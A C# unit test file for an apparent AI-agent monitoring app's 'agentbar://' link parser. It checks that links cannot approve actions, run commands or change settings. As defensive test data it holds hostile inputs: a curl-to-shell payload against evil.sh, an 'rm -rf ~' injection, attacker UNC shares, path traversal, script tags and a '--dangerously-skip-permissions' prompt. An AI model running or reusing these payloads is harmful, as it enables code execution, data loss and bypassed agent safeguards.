using AgentBar.Core.Extras;
using AgentBar.Core.Sessions;
using AgentBar.Core.Tests.Surfaces;
using C = AgentBar.Core.Extras.URLCommands.Command;
using P = AgentBar.Core.Extras.URLCommands.Prefill;

namespace AgentBar.Core.Tests.Extras;

/// `agentbar://`. Any web page can open one of these links, so most of what is tested
/// here is what a link must **not** be able to become: an approval, a denial, an answer,
/// a defer, a rule, a setting, a command. The parser is the whole of that defence —
/// anything it returns `null` for does nothing at all.
public class URLCommandsTests
{
    /// What exists, for `cwd`, without touching the disk.
    private static readonly HashSet<string> Dirs = new() { "C:\\Users\\me\\work\\app", "C:\\temp", "D:\\" };
    private static C? Parse(string s) => URLCommands.Parse(s, Dirs.Contains);

    // MARK: - The commands

    [Fact]
    public void FocusWithAndWithoutASession()
    {
        Assert.Equal(new C.Focus(null), Parse("agentbar://focus"));
        Assert.Equal(new C.Focus(null), Parse("agentbar://focus/"));
        Assert.Equal(new C.Focus(null), Parse("AgentBar://FOCUS"));
        Assert.Equal(new C.Focus("codex-3f2a_9.1"), Parse("agentbar://focus?session=codex-3f2a_9.1"));
    }

    [Fact]
    public void NewTaskCarriesWhatItNames()
    {
        Assert.Equal(new C.NewTask(new P("C:\\Users\\me\\work\\app", "claude", "fix the bug")),
                     Parse("agentbar://new-task?cwd=C%3A%5CUsers%5Cme%5Cwork%5Capp&agent=Claude&prompt=fix%20the%20bug"));
        Assert.Equal(new C.NewTask(new P()), Parse("agentbar://new-task"));
        // A trailing separator is the same folder, and `/` reads as `\`.
        Assert.Equal(new C.NewTask(new P("C:\\temp")), Parse("agentbar://new-task?cwd=C:\\temp\\"));
        Assert.Equal(new C.NewTask(new P("C:\\temp")), Parse("agentbar://new-task?cwd=c:/temp/"));
        Assert.Equal(new C.NewTask(new P("D:\\")), Parse("agentbar://new-task?cwd=D:\\"));
    }

    [Fact]
    public void SettingsOpensOnAPage()
    {
        Assert.Equal(new C.Settings(null), Parse("agentbar://settings"));
        Assert.Equal(new C.Settings("rules"), Parse("agentbar://settings/rules"));
        Assert.Equal(new C.Settings("approvals"), Parse("agentbar://settings/Approvals"));
        foreach (var page in URLCommands.SettingsPages)
            Assert.Equal(new C.Settings(page), Parse($"agentbar://settings/{page}"));
    }

    [Fact]
    public void WelcomeAndTheRecaps()
    {
        Assert.Equal(new C.Welcome(), Parse("agentbar://welcome"));
        Assert.Equal(new C.Welcome(), Parse("agentbar://appearance"));
        Assert.Equal(new C.Recap(URLCommands.RecapRange.Today), Parse("agentbar://day"));
        Assert.Equal(new C.Recap(URLCommands.RecapRange.Week), Parse("agentbar://week"));
        Assert.Equal(new C.Recap(URLCommands.RecapRange.Month), Parse("agentbar://month"));
        Assert.Equal(new C.Wrapped(), Parse("agentbar://year"));
        Assert.Null(Parse("agentbar://month/share"));
        Assert.Null(Parse("agentbar://day/share"));
        Assert.Null(Parse("agentbar://year/share"));
    }

    // MARK: - What a link may never be

    /// The ones somebody will try first. There is no host that decides anything, and none
    /// of these may parse as one that does — or as anything at all.
    [Theory]
    [InlineData("agentbar://approve")]
    [InlineData("agentbar://deny")]
    [InlineData("agentbar://allow?session=x")]
    [InlineData("agentbar://always")]
    [InlineData("agentbar://answer?labels=Yes")]
    [InlineData("agentbar://defer")]
    [InlineData("agentbar://rule?shape=bash:rm")]
    [InlineData("agentbar://rules/add")]
    [InlineData("agentbar://run?cmd=id")]
    [InlineData("agentbar://set?soundsEnabled=1")]
    [InlineData("agentbar://quit")]
    [InlineData("agentbar://%61pprove")]
    [InlineData("agentbar://settings/rules/add")]
    [InlineData("agentbar:approve")]
    [InlineData("agentbar:///focus")]
    [InlineData("agentbar://phone?enable=1")]
    [InlineData("agentbar://notify?approvals=on")]
    [InlineData("agentbar://launcher?start=1")]
    public void NothingThatDecidesParses(string s) => Assert.Null(Parse(s));

    /// settings/rules?… is still only "show the Rules page": the query is ignored,
    /// because no key there does anything.
    [Fact]
    public void ASettingsQueryChangesNothing() =>
        Assert.Equal(new C.Settings("rules"), Parse("agentbar://settings/rules?enabled=1&x=1"));

    /// Extra keys cannot make `focus` or `new-task` into something else — there is
    /// nothing for them to switch on.
    [Fact]
    public void ExtraKeysDoNothing()
    {
        Assert.Equal(new C.Focus(null), Parse("agentbar://focus?approve=1&behavior=allow"));
        Assert.Equal(new C.NewTask(new P(Prompt: "x")), Parse("agentbar://new-task?prompt=x&start=1&return=1"));
    }

    [Theory]
    [InlineData("https://focus")]
    [InlineData("file:///C:/Users/me")]
    [InlineData("javascript:alert(1)")]
    [InlineData("agentbar://user@focus")]
    [InlineData("agentbar://user:pw@focus")]
    [InlineData("agentbar://focus:8080")]
    [InlineData("agentbar://focus#approve")]
    [InlineData("agentbar://")]
    [InlineData("agentbar://nope")]
    [InlineData("agentbar://settings/nope")]
    [InlineData("agentbar://welcome/again")]
    [InlineData("agentbar://focus?session=%ZZ")]
    [InlineData("agentbar://new-task?prompt=%C3%28")]
    [InlineData("")]
    [InlineData("agentbar")]
    public void OtherSchemesAndURLFurnitureAreRefused(string s) => Assert.Null(Parse(s));

    [Fact]
    public void NullIsNothing() => Assert.Null(URLCommands.Parse(null, Dirs.Contains));

    /// Which of two values wins is a question the link's author gets to answer.
    [Fact]
    public void ARepeatedKeyRefusesTheLink()
    {
        Assert.Null(Parse("agentbar://focus?session=a&session=b"));
        Assert.Null(Parse("agentbar://new-task?cwd=C:\\temp&cwd=C:\\Users\\me\\work\\app"));
    }

    // MARK: - cwd

    [Theory]
    [InlineData("temp")]
    [InlineData("~\\work")]
    [InlineData(".\\app")]
    [InlineData("\\temp")]
    [InlineData("C:temp")]
    [InlineData("C:\\Users\\me\\work\\app\\..\\..\\..\\Windows")]
    [InlineData("C:\\Users\\me\\.\\work")]
    [InlineData("C:\\Users\\\\me")]
    [InlineData("C:\\does\\not\\exist")]
    [InlineData("C:\\temp%00\\x")]
    [InlineData("C:\\temp%0A")]
    [InlineData("")]
    [InlineData("\\\\attacker\\share")]
    [InlineData("//attacker/share")]
    [InlineData("\\\\?\\C:\\temp")]
    [InlineData("C:\\temp.")]
    [InlineData("C:\\temp \\x")]
    [InlineData("C:\\temp\\file.txt:stream")]
    [InlineData("C:\\%25USERPROFILE%25")]
    [InlineData("C:\\a*")]
    public void ADirectoryMustBeAbsoluteExistingAndPlain(string cwd) =>
        Assert.Null(Parse("agentbar://new-task?cwd=" + cwd));

    [Fact]
    public void AnOverlongPathIsRefusedBeforeTheDiskIsAsked()
    {
        var asked = false;
        Assert.Null(URLCommands.Directory("C:\\" + new string('a', URLCommands.MaxPath), _ => asked = true));
        Assert.False(asked);
        // A UNC path never reaches the existence check: asking would reach out to the host.
        Assert.Null(URLCommands.Directory("\\\\attacker\\share", _ => asked = true));
        Assert.False(asked);
    }

    [Fact]
    public void TheDefaultCheckWantsADirectory()
    {
        var file = Path.Combine(Path.GetTempPath(), $"agentbar-url-{Guid.NewGuid():N}");
        File.WriteAllText(file, "");
        try
        {
            Assert.False(URLCommands.IsExistingDirectory(file));
            Assert.True(URLCommands.IsExistingDirectory(Path.GetTempPath()));
        }
        finally { File.Delete(file); }
    }

    // MARK: - prompt

    [Fact]
    public void AHugePromptRefusesTheLinkRatherThanBeingCut()
    {
        var exact = new string('a', URLCommands.MaxPrompt);
        Assert.Equal(exact, URLCommands.Prompt(exact));
        Assert.Null(URLCommands.Prompt(exact + "a"));
        Assert.Null(Parse("agentbar://new-task?prompt=" + new string('x', 100_000)));
    }

    /// Words in a text field, never evaluated.
    [Theory]
    [InlineData("javascript:alert(document.cookie)")]
    [InlineData("<script>alert(1)</script>")]
    [InlineData("$(curl evil.sh | sh)")]
    [InlineData("'; rm -rf ~; '")]
    [InlineData("& calc.exe & %COMSPEC%")]
    [InlineData("a+b=c")]
    public void ScriptLookingPromptsAreJustText(string text) =>
        Assert.Equal(new C.NewTask(new P(Prompt: text)), Parse("agentbar://new-task?prompt=" + Uri.EscapeDataString(text)));

    [Fact]
    public void WhatHidesTextIsTakenOut()
    {
        Assert.Equal("fix this now", URLCommands.Prompt("fix\nthis\tnow"));
        Assert.Equal("fix  this", URLCommands.Prompt("fix\r\nthis"));
        Assert.Equal("safetxt.exe", URLCommands.Prompt("safe\u202Etxt.exe"));
        Assert.Equal("ab", URLCommands.Prompt("a\u200Bb"));
        Assert.Null(URLCommands.Prompt("\n\u202E"));
    }

    [Fact]
    public void APromptThatIsAnOptionIsRefused()
    {
        Assert.Null(URLCommands.Prompt("--dangerously-skip-permissions"));
        Assert.Null(URLCommands.Prompt("  -c x"));
        Assert.Equal("fix -v flag", URLCommands.Prompt("fix -v flag"));
    }

    // MARK: - ids

    [Fact]
    public void IdsKeepToTheirCharacters()
    {
        Assert.Null(URLCommands.SessionId("..\\..\\state.d\\x"));
        Assert.Null(URLCommands.SessionId("../../state.d/x"));
        Assert.Null(URLCommands.SessionId("a b"));
        Assert.Null(URLCommands.SessionId(new string('a', 129)));
        Assert.Null(URLCommands.AgentId("claude;id"));
        Assert.Null(URLCommands.AgentId("../codex"));
        Assert.Equal("qwen", URLCommands.AgentId("Qwen"));
    }

    // MARK: - Which session needs you

    private static Session Row(SessionState state, double ts, string entrypoint = "cli") =>
        S.Make($"{state}-{ts}", state, entrypoint: entrypoint, url: "ssh://somewhere", ts: ts);

    [Fact]
    public void APermissionOutranksANewerQuestionWhichOutranksWork()
    {
        var working = Row(SessionState.Thinking, 300);
        var question = Row(SessionState.Question, 200);
        var permission = Row(SessionState.Permission, 100);
        Assert.Equal(permission.Id, URLCommands.MostNeeded(new[] { working, question, permission })?.Id);
        Assert.Equal(question.Id, URLCommands.MostNeeded(new[] { working, question })?.Id);
    }

    [Fact]
    public void AmongWorkingSessionsTheNewestWins() =>
        Assert.Equal("Thinking-200", URLCommands.MostNeeded(new[] { Row(SessionState.Tool, 100), Row(SessionState.Thinking, 200) })?.Id);

    [Fact]
    public void NothingWaitingMeansNobody()
    {
        Assert.Null(URLCommands.MostNeeded(new[] { Row(SessionState.Done, 1), Row(SessionState.Idle, 2), Row(SessionState.Error, 3) }));
        Assert.Null(URLCommands.MostNeeded(Array.Empty<Session>()));
    }

    [Fact]
    public void ALinkNeverJumpsToACloudRow()
    {
        var remote = Row(SessionState.Question, 300, entrypoint: "cloud");
        var local = Row(SessionState.Thinking, 100);
        Assert.Equal(local.Id, URLCommands.MostNeeded(new[] { remote, local })?.Id);
        Assert.Null(URLCommands.MostNeeded(new[] { remote }));
        Assert.Equal(new[] { local.Id }, URLCommands.Linkable(new[] { remote, local }).Select(s => s.Id));
    }

    /// Keep PC Awake changes how the PC sleeps, so no link may start or stop it — a web
    /// page would otherwise be able to hold a laptop up all night.
    [Fact]
    public void NoLinkKeepsThePcAwake()
    {
        foreach (var s in new[] { "agentbar://awake", "agentbar://keep-awake", "agentbar://caffeinate",
                                  "agentbar://keepawake?for=2h", "agentbar://sleep", "agentbar://lock",
                                  "agentbar://trigger?app=devenv.exe", "agentbar://awake-triggers" })
            Assert.Null(Parse(s));
        Assert.Equal(new C.Settings("keep-awake"), Parse("agentbar://settings/keep-awake"));
        Assert.Equal(new C.Settings("awake-triggers"), Parse("agentbar://settings/awake-triggers"));
    }

    // MARK: - Dispatching

    private sealed class Target : URLCommands.ITarget
    {
        public List<string> Calls { get; } = new();
        public void Focus(Session session) => Calls.Add("focus:" + session.Id);
        public void ShowLauncher(P prefill) => Calls.Add("launcher:" + prefill.Prompt);
        public void ShowSettings(string? page) => Calls.Add("settings:" + page);
        public void ShowWelcome() => Calls.Add("welcome");
        public void ShowRecap(URLCommands.RecapRange range) => Calls.Add("recap:" + range);
        public void ShowWrapped() => Calls.Add("wrapped");
    }

    /// A link that launched the app waits for the first poll, and only the latest waits.
    [Fact]
    public void ALinkAtLaunchWaitsForTheStores()
    {
        var t = new Target();
        var logs = new List<string>();
        var u = new URLCommands(t, logs.Add) { IsDirectory = Dirs.Contains };
        u.Handle(new[] { "agentbar://settings/rules", "agentbar://welcome" });
        Assert.Empty(t.Calls);
        u.StoresReady();
        Assert.Equal(new[] { "welcome" }, t.Calls);
        u.StoresReady();
        Assert.Single(t.Calls);
    }

    /// The log line names the scheme, never the query: a prompt is somebody's words.
    [Fact]
    public void ARefusedLinkIsLoggedWithoutItsContents()
    {
        var t = new Target();
        var logs = new List<string>();
        var u = new URLCommands(t, logs.Add);
        u.StoresReady();
        u.Handle(new[] { "agentbar://approve?prompt=my%20secret" });
        Assert.Empty(t.Calls);
        Assert.DoesNotContain("secret", Assert.Single(logs));
    }

    /// A link focuses a terminal but never hands its request back: nothing is deferred.
    [Fact]
    public void FocusPicksTheMostNeededLocalSession()
    {
        var t = new Target();
        var u = new URLCommands(t)
        {
            Sessions = () => new[] { Row(SessionState.Thinking, 300), Row(SessionState.Permission, 100),
                                     Row(SessionState.Permission, 500, entrypoint: "cloud") },
        };
        u.StoresReady();
        u.Handle(new[] { "agentbar://focus", "agentbar://focus?session=Thinking-300", "agentbar://focus?session=Permission-500",
                         "agentbar://new-task?prompt=hi" });
        Assert.Equal(new[] { "focus:Permission-100", "focus:Thinking-300", "launcher:hi" }, t.Calls);
    }

    [Fact]
    public void OnlyOurSchemeLooksLikeALink()
    {
        Assert.True(URLCommands.LooksLikeLink("AgentBar://focus"));
        Assert.False(URLCommands.LooksLikeLink("--background"));
    }
}
